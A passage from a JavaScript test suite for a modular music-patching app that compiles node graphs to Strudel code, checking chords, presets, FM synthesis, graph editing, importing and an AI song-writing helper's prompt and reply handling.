  check('chord events carry the location of their chord token (for highlighting steps)', locs.some((l) => r1.segments.some((s) => s.node === ch.id && s.step !== undefined && l.start >= s.from && l.end <= s.to)));
  const g2 = { v: 1, nodes: [ch, ar, ep, o], wires: [{ id: 'a', from: { node: ch.id, port: 'out' }, to: { node: ar.id, port: 'in' } }, { id: 'a2', from: { node: ar.id, port: 'out' }, to: { node: ep.id, port: 'in' } }, { id: 'b', from: { node: ep.id, port: 'out' }, to: { node: o.id, port: 'in' } }] };
  const r2 = compile(g2);
  const e2 = (await evaluate(r2.code, false)).queryArc(0, 1).filter((h) => h.hasOnset());
  check('Arpeggiate turns the chord into 4 one-at-a-time notes', r2.code.includes('.arp("<[0 1 2 1] [0 1 2 3 2 1]') && e2.length === 4 && new Set(e2.map((h) => h.whole.begin.valueOf())).size === 4);
  // with a Key plugged in, steps are degrees
  const ky = makeNode('key', 0, 0, { root: 'A', scale: 'minor' });
  ch.params.cells = [[0, ''], [5, ''], [2, '7'], [6, '7']].map(([i, ext]) => ({ sym: null, d: { i, ext }, len: 1 }));
  const g3 = { v: 1, nodes: [ky, ch, ep, o], wires: [{ id: 'k', from: { node: ky.id, port: 'out' }, to: { node: ch.id, port: 'key' } }, { id: 'a', from: { node: ch.id, port: 'out' }, to: { node: ep.id, port: 'in' } }, { id: 'b', from: { node: ep.id, port: 'out' }, to: { node: o.id, port: 'in' } }] };
  check('plugging in a Key turns degrees into that key\'s chords (i VI III7 VII7 in A minor)', compile(g3).code.includes('chord("<Am F C^7 G7>")'));
}

{
  const g = LESSONS.find((l) => l.id === 'chords').graph();
  const r = compile(g);
  console.log(r.code);
  check('lesson 18 writes the progression from the key (Am F C G)', r.code.includes('chord("<Am F C G>")'));
  const ev = (await evaluate(r.code, false)).queryArc(0, 1).filter((h) => h.hasOnset());
  check('lesson 18 plays the chord on the piano and arpeggiates it on the guitar', ev.some((h) => h.value.s === 'gm_epiano1') && ev.filter((h) => h.value.s === 'gm_acoustic_guitar_nylon').length >= 4);
}

{
  const N = (t, p = {}) => makeNode(t, 0, 0, p);
  const mel = N('melody', { scale: 'off' }), syn = N('synth'), fil = N('filter', { cutoff: 700 }), out = N('output');
  const W = (a, b) => ({ id: Math.random().toString(36), from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } });
  const g = { v: 1, nodes: [mel, syn, fil, out], wires: [W(mel, syn), W(syn, fil), W(fil, out)] };
  check('plays normally by default', compile(g).code.includes('.lpf(700)'));
  fil.muted = true;
  const byp = compile(g);
  const live = (c) => c.code.replace(/^\s*\/\/.*$/gm, '');   // what runs: a switched-off module stays in the code as comment lines
  check('bypassing an effect lets the sound through without it (its line stays as a comment)', byp.code.includes('$: note(') && !live(byp).includes('.lpf(700)') && /\/\/ \.lpf\(700\)/.test(byp.code) && byp.issues.length === 0);
  fil.muted = false; mel.muted = true;
  const mu = compile(g);
  check('muting a source silences everything after it, with no warnings (the block stays as comments)', !live(mu).includes('$:') && /\/\/ \$: /.test(mu.code) && mu.issues.length === 0 && mu.played === 0);
  const rh = N('rhythm'), sm = N('sample', { name: 'sd' }); rh.muted = true;
  const g2 = { v: 1, nodes: [rh, sm, out], wires: [W(rh, sm), W(sm, out)] };
  check('muting a rhythm silences the Sample it drives (instead of playing it plain)', !live(compile(g2)).includes('$:') && compile(g2).issues.length === 0);
}

{
  const { chordSemis, chordNoteNames, PRESETS, presetCells, chordSymbol } = await import('../src/chords.js');
  check('chord shapes: Am7 uses A C E G, C^7 uses C E G B', chordNoteNames('Am7').join('') === 'ACEG' && chordNoteNames('C^7').join('') === 'CEGB' && chordSemis('Am7').join() === '9,12,16,19');
  const popCells = presetCells(PRESETS.find((p) => p.id === 'pop'));
  check('Pop preset in C major is C G Am F', popCells.map((c) => c.sym).join(' ') === 'C G Am F' && popCells.map((c) => c.d.i).join() === '0,4,5,3');
  const ch = makeNode('chords', 0, 0, {});
  ch.params.steps = 8; ch.params.cells = presetCells(PRESETS.find((p) => p.id === 'canon'));
  const sy = makeNode('synth', 0, 0), o = makeNode('output', 0, 0);
  const gg = { v: 1, nodes: [ch, sy, o], wires: [{ id: 'a', from: { node: ch.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'b', from: { node: sy.id, port: 'out' }, to: { node: o.id, port: 'in' } }] };
  check('Canon preset compiles to 8 chords', compile(gg).code.includes('chord("<C G Am Em F C F G>")'));
  check('every preset compiles and voices', PRESETS.every((p) => { const c2 = makeNode('chords', 0, 0, {}); c2.params.steps = p.degrees.length; c2.params.cells = presetCells(p); return /chord\("<[^"]+>"\)/.test(compile({ v: 1, nodes: [c2, sy, o], wires: [{ id: 'a', from: { node: c2.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'b', from: { node: sy.id, port: 'out' }, to: { node: o.id, port: 'in' } }] }).code); }));
}

{
  const a = makeNode('melody', 0, 0), b = makeNode('synth', 0, 0), c = makeNode('output', 0, 0), d = makeNode('fast', 0, 0);
  const g = { v: 1, nodes: [a, b, c, d], wires: [], groups: [{ id: 'g1', name: 'Lead', nodes: [a.id, b.id, 'gone'], collapsed: true }, { id: 'g2', name: 'x', nodes: [b.id, 'gone2'] }, { id: 'g3', name: 'Solo', nodes: [c.id] }] };
  normalize(g);
  check('groups: dead members are dropped, a module belongs to one group, a group needs two modules', g.groups && g.groups.length === 1 && g.groups[0].nodes.join() === a.id + ',' + b.id);
  const { strudelFile, parseImport } = await import('../src/io.js');
  const back = parseImport(strudelFile(g));
  check('groups survive export and import, and grouping does not change the code', !back.error && back.graph.groups?.[0]?.name === 'Lead' && compile(g).code === compile({ ...g, groups: undefined }).code);
}

{
  const { bjorklund, signal, filterDb } = await import('../src/previews.js');
  // the euclid picture must be the rhythm Strudel really plays
  let allMatch = true; const bad = [];
  for (const [k, n] of [[3, 8], [5, 8], [2, 5], [7, 16], [4, 9], [1, 4], [5, 12]]) {
    const ev = (await evaluate('$: s("x").euclid(' + k + ',' + n + ')', false)).queryArc(0, 1).filter((h) => h.hasOnset());
    const real = Array(n).fill(false);
    ev.forEach((h) => { real[Math.round(h.whole.begin.valueOf() * n)] = true; });
    const mine = bjorklund(k, n);
    if (mine.join() !== real.join()) { allMatch = false; bad.push(k + ',' + n + ' mine ' + mine.map((x) => (x ? 'x' : '.')).join('') + ' strudel ' + real.map((x) => (x ? 'x' : '.')).join('')); }
  }
  check('Euclid picture matches the rhythm Strudel plays' + (bad.length ? ' [' + bad.join(' | ') + ']' : ''), allMatch);
  check('wave pictures follow Strudel signals (sine starts mid and rises, saw rises, square flips at half)', Math.abs(signal('sine', 0) - 0.5) < 1e-9 && Math.abs(signal('sine', 0.25) - 1) < 1e-9 && signal('saw', 0.5) === 0.5 && signal('square', 0.25) === 0 && signal('square', 0.75) === 1 && signal('tri', 0.5) === 1);
  const sig = (shape, t) => (shape);
  const real = (await evaluate('$: s("x").lpf(sine.range(0, 1).segment(4))', false)).queryArc(0, 1).filter((h) => h.hasOnset()).length;
  check('filter picture: low-pass passes lows and cuts highs, high-pass the opposite, band-pass peaks at the cutoff', filterDb('lpf', '12db', 1000, 0, 100) > -1 && filterDb('lpf', '12db', 1000, 0, 10000) < -30 && filterDb('hpf', '12db', 1000, 0, 100) < -30 && filterDb('hpf', '12db', 1000, 0, 10000) > -1 && filterDb('bpf', '12db', 1000, 0, 1000) > filterDb('bpf', '12db', 1000, 0, 100) + 10);
  check('resonance lifts the peak at the cutoff, and a steeper slope cuts faster', filterDb('lpf', '12db', 1000, 12, 1000) > filterDb('lpf', '12db', 1000, 0, 1000) + 8 && filterDb('lpf', '24db', 1000, 0, 4000) < filterDb('lpf', '12db', 1000, 0, 4000) - 10);
}

{
  const { describe } = await import('../src/catalog.js');
  check('only the two public-domain libraries are credited to Switch Angel', /Switch Angel/.test(describe('breaks')) && /Switch Angel/.test(describe('swpad')) && !/Switch Angel/.test(describe('breaks125')) && /Break loop/.test(describe('breaks165')));
}

{
  const events = async (id) => (await evaluate(compile(LESSONS.find((l) => l.id === id).graph()).code, false)).queryArc(0, 2).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()} ${h.value.s}`).sort();
  const a = await events('repeats'), b = await events('grid');
  check('lesson 4 (grid) plays the same events as lesson 3 (bd*2 [bd sd])', a.length === 8 && JSON.stringify(a) === JSON.stringify(b));
  if (JSON.stringify(a) !== JSON.stringify(b)) console.log(a, b);
  console.log(compile(LESSONS.find((l) => l.id === 'grid').graph()).code);
}


{
  const { FM_PRESETS, MODULES } = await import('../src/modules.js');
  const keys = new Set(MODULES.fm.params.map((x) => x.key));
  check('every FM preset sets real FM knobs, inside their ranges', FM_PRESETS.length >= 6 && FM_PRESETS.every((pr) => Object.entries(pr.params).every(([k, v]) => { const sp = MODULES.fm.params.find((x) => x.key === k); return keys.has(k) && v >= sp.min && v <= sp.max; })));
  const code = compile(LESSONS.find((l) => l.id === 'duck').graph()).code;
  check('duck lesson: the ducked sound is written before the trigger (an orbit exists once something has played on it)', code.indexOf('.orbit(3)') > -1 && code.indexOf('.orbit(3)') < code.indexOf('.duck("3")'));
  const fmp = compile(LESSONS.find((l) => l.id === 'fm-presets').graph()).code;
  check('FM presets lesson: four FM sounds in a cat()', (fmp.match(/\.fm\(/g) || []).length === 4 && fmp.includes('cat('));
  check('lessons are numbered 1..N in order', LESSONS.every((l, k) => l.title.startsWith(`${k + 1} · `)));
}
{
  const { DRUM_PRESETS } = await import('../src/modules.js');
  const { emptyGraph } = await import('../src/graph.js');
  let ok = DRUM_PRESETS.length >= 8;
  for (const pr of DRUM_PRESETS) {
    const g = emptyGraph();
    const d = makeNode('drums', 0, 0, JSON.parse(JSON.stringify(pr.params))), o = makeNode('output', 0, 0);
    g.nodes.push(d, o); g.wires.push({ id: 'w1', from: { node: d.id, port: 'out' }, to: { node: o.id, port: 'in' } });
    try {
      const ev = (await evaluate(compile(g).code, false)).queryArc(0, 1).filter((h) => h.hasOnset());
      if ((!ev.length && pr.id !== 'blank') || pr.params.tracks.some((t) => t.cells.length !== pr.params.steps)) ok = false;   // the blank template is meant to be silent
    } catch { ok = false; }
  }
  check('every drum kit preset compiles, plays, and has rows as long as its steps', ok);
}
{
  const { emptyGraph } = await import('../src/graph.js');
  const fmIssues = (wave) => {
    const g = emptyGraph(), N = (t, p = {}) => makeNode(t, 0, 0, p);
    const m = N('melody'), sy = N('synth', { wave }), f = N('fm'), o = N('output');
    g.nodes.push(m, sy, f, o);
    g.wires.push({ id: 'a', from: { node: m.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'b', from: { node: sy.id, port: 'out' }, to: { node: f.id, port: 'in' } }, { id: 'c', from: { node: f.id, port: 'out' }, to: { node: o.id, port: 'in' } });
    return compile(g).issues.filter((i) => i.node === f.id && /FM has no effect/.test(i.msg)).length;
  };
  check('FM warns on a recorded instrument (gm_sitar, piano) but not on a synth wave', fmIssues('gm_sitar') === 1 && fmIssues('piano') === 1 && fmIssues('sine') === 0 && fmIssues('supersaw') === 0);
  check('no lesson shows the FM warning', LESSONS.every((l) => !compile(l.graph()).issues.some((i) => /FM has no effect/.test(i.msg))));
}
{
  const { MELODY_TEMPLATES, makeCells } = await import('../src/modules.js');
  const { emptyGraph } = await import('../src/graph.js');
  const mk = (n, mode, steps) => { const g = emptyGraph(); const m = makeNode('melody', 0, 0, { steps, mode, cells: makeCells('melody', steps).map((c, i) => ({ ...c, d: i % 3, n: null })) }), o = makeNode('output', 0, 0); g.nodes.push(m, o); g.wires.push({ id: 'w', from: { node: m.id, port: 'out' }, to: { node: o.id, port: 'in' } }); return g; };
  const count = async (g, a, b) => (await evaluate(compile(g).code, false)).queryArc(a, b).filter((h) => h.hasOnset()).length;
  check('melody: 16 steps squeezed play 16 notes in one cycle; at a steady pace they take two cycles (8 per cycle)', (await count(mk(0, 'steps', 16), 0, 1)) === 16 && (await count(mk(0, 'pace', 16), 0, 1)) === 8 && (await count(mk(0, 'pace', 16), 0, 2)) === 16);
  let ok = MELODY_TEMPLATES.length >= 8;
  for (const t of MELODY_TEMPLATES) {
    const mode = t.degrees.length > 8 ? 'pace' : 'steps';
    const g = mk(0, mode, t.degrees.length); g.nodes[0].params.cells = t.degrees.map((d, i) => ({ n: null, d, len: t.len[i] || 1, vel: 1 }));
    try { if (!(await count(g, 0, 2))) ok = false; } catch { ok = false; }
  }
  check('every melody template compiles and plays', ok);
}
{
  const { extractCode, stripCode, reviewPrompt, STARTER_SYSTEM } = await import('../src/ai.js');
  const { importStrudel } = await import('../src/importer.js');
  const reply = 'Here you go\n```js\nsetcpm(90/4)\n$: s("bd ~ sd ~").bank("RolandTR808")\n```\nenjoy';
  check('AI helper: pulls the code block out of an answer, and the prose is what is left', extractCode(reply).startsWith('setcpm(90/4)') && !stripCode(reply).includes('setcpm') && extractCode('no code here') === '');
  check('AI helper: the review prompt carries the code, warnings and measurements', /bd sd/.test(reviewPrompt({ code: 's("bd sd")', issues: ['x'], measured: ['clipped'] })) && /clipped/.test(reviewPrompt({ code: 'a', measured: ['clipped'] })));
  check('AI helper: a reply in the allowed subset imports with nothing skipped', importStrudel(extractCode(reply)).report.skipped.length === 0 && /Strudel/.test(STARTER_SYSTEM));
}
{
  const { makeCells } = await import('../src/modules.js');
  const { emptyGraph } = await import('../src/graph.js');
  const { importStrudel } = await import('../src/importer.js');
  const wire = (g, a, b, port = 'in') => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
  const count = async (code, a, b) => (await evaluate(code, false)).queryArc(a, b).filter((h) => h.hasOnset()).length;
  // rhythm: 16 steps all on, into a sample
  const rg = (mode) => { const g = emptyGraph(); const r = makeNode('rhythm', 0, 0, { steps: 16, mode, cells: Array.from({ length: 16 }, () => ({ on: true, len: 1 })) }), sm = makeNode('sample', 0, 0, { name: 'hh' }), o = makeNode('output', 0, 0); g.nodes.push(r, sm, o); wire(g, r, sm); wire(g, sm, o); return g; };
  check('rhythm: 16 steps at a steady pace play 8 hits a cycle (two cycles long); squeezed they play 16', (await count(compile(rg('pace')).code, 0, 1)) === 8 && (await count(compile(rg('steps')).code, 0, 1)) === 16);
  // drums
  const dg = (mode) => { const g = emptyGraph(); const d = makeNode('drums', 0, 0, { steps: 16, mode, tracks: [{ name: 'hh', mute: false, cells: Array.from({ length: 16 }, () => ({ on: true })) }] }), o = makeNode('output', 0, 0); g.nodes.push(d, o); wire(g, d, o); return g; };
  check('drum machine: 16 steps at a steady pace play 8 hits a cycle', (await count(compile(dg('pace')).code, 0, 1)) === 8 && (await count(compile(dg('steps')).code, 0, 1)) === 16);
  // the code reads back: a steady-pace melody and rhythm import as the same mode and steps
  const mel = importStrudel('$: note("[c3 e3 g3 b3 c4 b3 g3 e3 c3 e3 g3 b3 c4 b3 g3 e3]/2").s("sawtooth")');
  const m = mel.graph?.nodes.find((n) => n.type === 'melody');
  check('importer: "[...16 steps]/2" comes back as a 16-step melody at a steady pace', !mel.error && m && m.params.steps === 16 && m.params.mode === 'pace' && mel.report.skipped.length === 0);
  const bad = importStrudel('$: note("[c3 e3 g3 b3 c4 b3 g3 e3 c3 e3 g3 b3 c4 b3 g3 e3]/3").s("sawtooth")');
  check('importer: a slowdown that is not steps over 8 is never guessed into a wrong pace: the pattern is kept exactly as written in a Strudel Code (pattern) module', !bad.error && bad.report.skipped.length === 0 && !bad.graph.nodes.some((n) => n.type === 'melody') && bad.graph.nodes.some((n) => n.type === 'codesource' && /\]\/3"\)/.test(n.params.code)));
  const back = importStrudel(compile(rg('pace')).code);
  check('rhythm at a steady pace survives code -> modules -> code', !back.error && back.graph.nodes.some((n) => n.type === 'rhythm' && n.params.mode === 'pace' && n.params.steps === 16));
}
{
  const { resizeCells, resizeTracks } = await import('../src/modules.js');
  const c8 = Array.from({ length: 8 }, (_, i) => ({ n: null, d: i % 3 === 0 ? i : null, len: 1, vel: 1 }));
  const c16 = resizeCells('melody', c8, 16);
  const tr = resizeTracks([{ name: 'bd', mute: false, cells: [{ on: true }, { on: false }, { on: true, x: 'rep2' }, { on: false }] }], 8);
  check('making a sequencer longer repeats the pattern it has (8 -> 16 plays it twice; also in drum rows); shrinking cuts it', c16.length === 16 && c16.every((c, i) => c.d === c8[i % 8].d) && c16[9] !== c16[1] && tr[0].cells[4].on === true && tr[0].cells[6].x === 'rep2' && resizeCells('melody', c16, 8).length === 8);
}
{
  const { emptyGraph, flowOrder, legalTargets, legalSources } = await import('../src/graph.js');
  const g = emptyGraph(), N = (t, x, y) => makeNode(t, x, y);
  const out = N('output', 900, 0), syn = N('synth', 400, 0), mel = N('melody', 0, 300), fil = N('filter', 600, 0), key = N('key', 0, 0);
  g.nodes.push(out, syn, mel, fil, key);
  g.wires.push({ id: 'a', from: { node: mel.id, port: 'out' }, to: { node: syn.id, port: 'in' } }, { id: 'b', from: { node: syn.id, port: 'out' }, to: { node: fil.id, port: 'in' } }, { id: 'c', from: { node: fil.id, port: 'out' }, to: { node: out.id, port: 'in' } });
  const ord = flowOrder(g);
  check('flow view order: sources first, then downstream in order, output last; every module listed once', ord.length === 5 && ord.indexOf(mel.id) < ord.indexOf(syn.id) && ord.indexOf(syn.id) < ord.indexOf(fil.id) && ord.indexOf(fil.id) < ord.indexOf(out.id) && new Set(ord).size === 5);
  const lt = legalTargets(g, mel.id);
  check('tap-to-connect: a melody can plug into the instrument but not into Output; a key can plug into the melody key input', lt.some((t) => t.node === syn.id && t.port === 'in') && !lt.some((t) => t.node === out.id) && legalTargets(g, key.id).some((t) => t.node === mel.id && t.port === 'key'));
  check('tap-to-connect: the sources that can feed the Instrument include the melody, not Output', legalSources(g, syn.id, 'in').includes(mel.id) && !legalSources(g, syn.id, 'in').includes(out.id));
  const loop = emptyGraph(); const f1 = N('filter', 0, 0), f2 = N('filter', 0, 0); loop.nodes.push(f1, f2); loop.wires.push({ id: 'l1', from: { node: f1.id, port: 'out' }, to: { node: f2.id, port: 'in' } }, { id: 'l2', from: { node: f2.id, port: 'out' }, to: { node: f1.id, port: 'in' } });
  check('flow view order does not hang on a feedback loop', flowOrder(loop).length === 2);
}
{
  const { EXAMPLE, parseReply, lintStarter, STARTER_SYSTEM, REFINE_SYSTEM } = await import('../src/ai.js');
  const { importStrudel } = await import('../src/importer.js');
  const ex = importStrudel(EXAMPLE);
  check('AI example song: imports with nothing skipped, compiles without warnings', !ex.error && ex.report.skipped.length === 0 && compile(ex.graph).issues.length === 0);
  const pat = await evaluate(EXAMPLE, false);
  const evs = (a, b) => pat.queryArc(a, b).filter((h) => h.hasOnset());
  check('AI example song: drums play in the first 8 cycles and drop out for the swell in the next 8', evs(0, 8).some((h) => h.value.s === 'bd') && !evs(8, 16).some((h) => h.value.s === 'bd') && evs(8, 16).some((h) => h.value.s === 'supersaw'));
  const rep = parseReply('PLAN: Key A minor.\nTwo sections.\n```js\nsetcpm(135/4)\n$: s("bd")\n```\nLIMITS: no real vocals');
  check('AI reply: plan, code and limits are read apart ("none" means no limits)', /A minor/.test(rep.plan) && rep.code.startsWith('setcpm') && rep.limits === 'no real vocals' && parseReply('LIMITS: none').limits === '');
  const bad = lintStarter('setcpm(120/4)\n$: cat(s("bd").gain(0), s("hh")).slow(2)', 'A 139 BPM track. Halfway through, the drums drop out into a lush detuned synth swell.');
  check('AI checks: silent placeholder, cat/slow sections, missing arrange, wrong BPM and a missing supersaw are all caught', bad.length >= 5 && /gain\(0\)/.test(bad.join()) && /139/.test(bad.join()) && /arrange/.test(bad.join()) && /supersaw/.test(bad.join()));
  check('AI checks: the example song passes its own checks for a description it fits', lintStarter(EXAMPLE, 'A 135 BPM track; halfway through the drums drop out into a lush detuned swell').length === 0);
  check('AI prompts: the starter prompt teaches arrange, supersaw and the reply shape; refine asks for the whole patch', /arrange\(\[/.test(STARTER_SYSTEM) && /supersaw/.test(STARTER_SYSTEM) && /PLAN:/.test(STARTER_SYSTEM) && /LIMITS:/.test(STARTER_SYSTEM) && /WHOLE updated patch/.test(REFINE_SYSTEM));
}
{
  const { emptyGraph, insertPlan } = await import('../src/graph.js');
  const g = emptyGraph(), N = (t) => makeNode(t, 0, 0);
  const mel = N('melody'), syn = N('synth'), out = N('output');
  g.nodes.push(mel, syn, out);
  const wN = { id: 'wn', from: { node: mel.id, port: 'out' }, to: { node: syn.id, port: 'in' } }, wS = { id: 'ws', from: { node: syn.id, port: 'out' }, to: { node: out.id, port: 'in' } };
  g.wires.push(wN, wS);
  check('drop into a cable: a transpose fits a notes cable, a reverb fits a sound cable, and each is refused on the other',
    !!insertPlan(g, wN, N('transpose')) && !insertPlan(g, wN, N('reverb')) && !!insertPlan(g, wS, N('reverb')) && !!insertPlan(g, wS, N('filter')) && !insertPlan(g, wS, N('transpose')));
  check('drop into a cable: modules with no input (a melody, a key), a second Output, and a module that already has cables are refused', !insertPlan(g, wS, N('melody')) && !insertPlan(g, wS, N('key')) && !insertPlan(g, wS, N('output')) && !insertPlan(g, wN, mel));
  const out2 = insertPlan(g, wS, N('reverb'));
  check('drop into a cable: the plan names the input the cable should plug into', out2 && out2.inPort === 'in');
}
{
  const { emptyGraph, removeNodesBridged } = await import('../src/graph.js');
  const { MODULES, PALETTE_GROUPS, CATEGORIES } = await import('../src/modules.js');
  const N = (t) => makeNode(t, 0, 0), W = (a, b, port = 'in') => ({ id: 'w' + a.id + b.id, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
  const mk = () => { const g = emptyGraph(), mel = N('melody'), tr = N('transpose'), syn = N('synth'), rv = N('reverb'), out = N('output'); g.nodes.push(mel, tr, syn, rv, out); g.wires.push(W(mel, tr), W(tr, syn), W(syn, rv), W(rv, out)); return { g, mel, tr, syn, rv, out }; };
  { const { g, mel, tr, syn } = mk(), n = removeNodesBridged(g, [tr.id]);
    check('delete bridges: removing a Transpose between a Melody and an Instrument joins them', n === 1 && g.wires.length === 3 && g.wires.some((w) => w.from.node === mel.id && w.to.node === syn.id) && !g.nodes.some((x) => x.id === tr.id)); }
  { const { g, syn, rv, out } = mk(); removeNodesBridged(g, [rv.id]);
    check('delete bridges: removing a Reverb joins the Instrument to the Output', g.wires.some((w) => w.from.node === syn.id && w.to.node === out.id)); }
  { const { g, mel, out } = mk(); const n = removeNodesBridged(g, [g.nodes[1].id, g.nodes[2].id, g.nodes[3].id]);
    check('delete bridges: a removed run of modules closes up where the kinds allow it (a Melody cannot plug into an Output, so nothing is joined)', n === 0 || g.wires.every((w) => !(w.from.node === mel.id && w.to.node === out.id))); }
  { const { g, mel, tr, syn } = mk(); const n = removeNodesBridged(g, [mel.id]);
    check('delete bridges: a module with nothing plugged into it leaves no new cable', n === 0 && g.wires.length === 3); }
  // handoff 0012 F1 (Codex): the same set of deleted modules must give the same board in any order; eligibility is decided on the original board and the whole set
  {
    const { checkBoard: cb } = await import('../src/share.js');
    const build = () => { const g = emptyGraph(), a = N('notetext'), b = N('notetext'), f = N('fast'), sy = N('synth'), o = N('output'); a.params.text = 'c3'; b.params.text = 'g3'; g.nodes.push(a, b, f, sy, o); g.wires.push(W(a, f), W(b, f), W(f, sy), W(sy, o)); return { g, a, b, f, sy, o }; };
    const sigOf = (g) => g.wires.map((w) => `${g.nodes.find((x) => x.id === w.from.node).type}>${g.nodes.find((x) => x.id === w.to.node).type}.${w.to.port}`).sort().join('|');
    const r1 = build(), r2 = build(); removeNodesBridged(r1.g, [r1.a.id, r1.f.id]); removeNodesBridged(r2.g, [r2.f.id, r2.a.id]);
    check('delete bridges: deleting the same modules in either order gives the same cables (Codex 0012 F1: Note Pattern + Fast with a second Note Pattern feeding Fast)', sigOf(r1.g) === sigOf(r2.g), sigOf(r1.g) + ' vs ' + sigOf(r2.g));
    check('delete bridges: a module that had two cables into its main input is not bridged, even when one of those sources is deleted too', !r1.g.wires.some((w) => w.to.node === r1.sy.id), sigOf(r1.g));
    const chain = () => { const g = emptyGraph(), m = N('melody'), t1 = N('transpose'), t2 = N('transpose'), sy = N('synth'), o = N('output'); g.nodes.push(m, t1, t2, sy, o); g.wires.push(W(m, t1), W(t1, t2), W(t2, sy), W(sy, o)); return { g, m, t1, t2, sy }; };
    const c1 = chain(), c2 = chain(); removeNodesBridged(c1.g, [c1.t1.id, c1.t2.id]); removeNodesBridged(c2.g, [c2.t2.id, c2.t1.id]);
    check('delete bridges: two modules in a row removed together close up to one cable, in either order', sigOf(c1.g) === sigOf(c2.g) && c1.g.wires.some((w) => w.from.node === c1.m.id && w.to.node === c1.sy.id), sigOf(c1.g) + ' vs ' + sigOf(c2.g));
  }
  // handoff 0012 F2 (Codex): a module can fit a cable and still make a board the safety check refuses (a Note Pattern c3*1024 into a default Fast asks for 2,048 events a cycle)
  {
    const { checkBoard: cb } = await import('../src/share.js');
    const { insertPlan: ip, spliceInto: sp } = await import('../src/graph.js');
    const g = emptyGraph(), a = N('notetext'), sy = N('synth'), o = N('output'); a.params.text = 'c3*1024'; g.nodes.push(a, sy, o); g.wires.push(W(a, sy), W(sy, o));
    const fast = N('fast'), wire = g.wires[0], plan = ip(g, wire, fast);
    check('insert on a cable: the board before the splice is accepted and the module is offered (it fits the cable)', !cb(JSON.parse(JSON.stringify(g))).error && !!plan);
    const trial = JSON.parse(JSON.stringify(g)); sp(trial, trial.wires[0], fast, plan);
    check('insert on a cable: the spliced copy is refused by the safety check (so the app keeps the old board and says why)', !!cb(trial).error && trial.wires.length === 3 && g.wires.length === 2, String(cb(trial).error || '').slice(0, 80));
  }
  { const { g, tr, syn } = mk(); const before = g.wires.length; g.wires.push({ id: 'wx', from: { node: tr.id, port: 'out' }, to: { node: g.nodes[3].id, port: 'in' } });
    removeNodesBridged(g, [tr.id]); const dup = g.wires.filter((w) => w.to.node === syn.id).length;
    check('delete bridges: a new cable is not added twice and every cable left points at a module that exists', dup === 1 && g.wires.every((w) => g.nodes.some((x) => x.id === w.from.node) && g.nodes.some((x) => x.id === w.to.node))); }
  const listed = new Set(Object.values(PALETTE_GROUPS).flatMap((gs) => gs.flatMap(([, ts]) => ts)));
  check('module list: every module named in a group exists, and none is named twice', [...listed].every((t) => MODULES[t]) && Object.values(PALETTE_GROUPS).flatMap((gs) => gs.flatMap(([, ts]) => ts)).length === listed.size);
  check('module list: every Transform and Effects module is in a sub-group', Object.entries(MODULES).filter(([, d]) => d.cat === 'transform' || d.cat === 'effect').every(([t]) => listed.has(t)));
}
{
  const { emptyGraph } = await import('../src/graph.js');
  const fmWarn = (wave) => {
    const g = emptyGraph(), N = (t, p = {}) => makeNode(t, 0, 0, p);
    const m = N('melody'), sy = N('synth', { wave }), f = N('fm'), o = N('output');
    g.nodes.push(m, sy, f, o);
    g.wires.push({ id: 'a', from: { node: m.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'b', from: { node: sy.id, port: 'out' }, to: { node: f.id, port: 'in' } }, { id: 'c', from: { node: f.id, port: 'out' }, to: { node: o.id, port: 'in' } });
    return compile(g).issues.filter((i) => i.node === f.id && /harsh/.test(i.msg)).length;
  };
  check('FM hint: a sawtooth, square or supersaw carrier is called harsh; sine and triangle are not', fmWarn('sawtooth') === 1 && fmWarn('supersaw') === 1 && fmWarn('sine') === 0 && fmWarn('triangle') === 0);
  const { MODULES } = await import('../src/modules.js');
  const ix = MODULES.fm.params.find((q) => q.key === 'index');
  check('FM defaults are gentle: index 1.5 on a cubic dial, with a decaying brightness', ix.def === 1.5 && ix.log === true && MODULES.fm.params.find((q) => q.key === 'sustain').def <= 0.5);
}
{
  const { MODULES, FM_ALGORITHMS, fmLinkKey, fmLinks, fmAlgorithmOf, FM_PRESETS } = await import('../src/modules.js');
  const { emptyGraph } = await import('../src/graph.js');
  const keys = new Set(MODULES.fm.params.map((q) => q.key));
  const setAlgo = (al) => { const p = {}; for (let i = 1; i <= 4; i++) for (let j = 0; j <= 4; j++) if (i !== j && keys.has(fmLinkKey(i, j))) p[fmLinkKey(i, j)] = 0; for (const [a, b, amt] of al.links) p[fmLinkKey(a, b)] = amt; return p; };
  check('FM algorithms: every link is a real dial in range, and each algorithm is recognised from its own settings', FM_ALGORITHMS.length >= 8 && FM_ALGORITHMS.every((al) => al.links.every(([a, b, amt]) => { const sp = MODULES.fm.params.find((q) => q.key === fmLinkKey(a, b)); return sp && amt >= sp.min && amt <= sp.max; }) && fmAlgorithmOf({ ...Object.fromEntries([...keys].map((k) => [k, 0])), ...setAlgo(al) }) === al.id));
  // each algorithm plays in real Strudel, and the code carries its links
  let ok = true, why = '';
  for (const al of FM_ALGORITHMS) {
    const g = emptyGraph(), N = (t, p = {}) => makeNode(t, 0, 0, p);
    const m = N('melody'), sy = N('synth', { wave: 'sine' }), f = N('fm', setAlgo(al)), o = N('output');
    g.nodes.push(m, sy, f, o);
    g.wires.push({ id: 'a', from: { node: m.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'b', from: { node: sy.id, port: 'out' }, to: { node: f.id, port: 'in' } }, { id: 'c', from: { node: f.id, port: 'out' }, to: { node: o.id, port: 'in' } });
    const code = compile(g).code;
    try { const ev = (await evaluate(code, false)).queryArc(0, 1).filter((h) => h.hasOnset()); const v = ev[0]?.value || {}; if (!ev.length) { ok = false; why += al.id + ' silent; '; } for (const [a, b] of al.links) { const call = a === b + 1 ? (a === 1 ? 'fmi' : 'fmi' + a) : 'fmi' + a + b; if (!(v[call] > 0)) { ok = false; why += `${al.id}: ${call} missing; `; } } } catch (e) { ok = false; why += al.id + ' ' + e.message + '; '; }
  }
  check('FM algorithms: each one plays in Strudel and writes its links' + (why ? ' [' + why + ']' : ''), ok);
  // per-operator envelopes
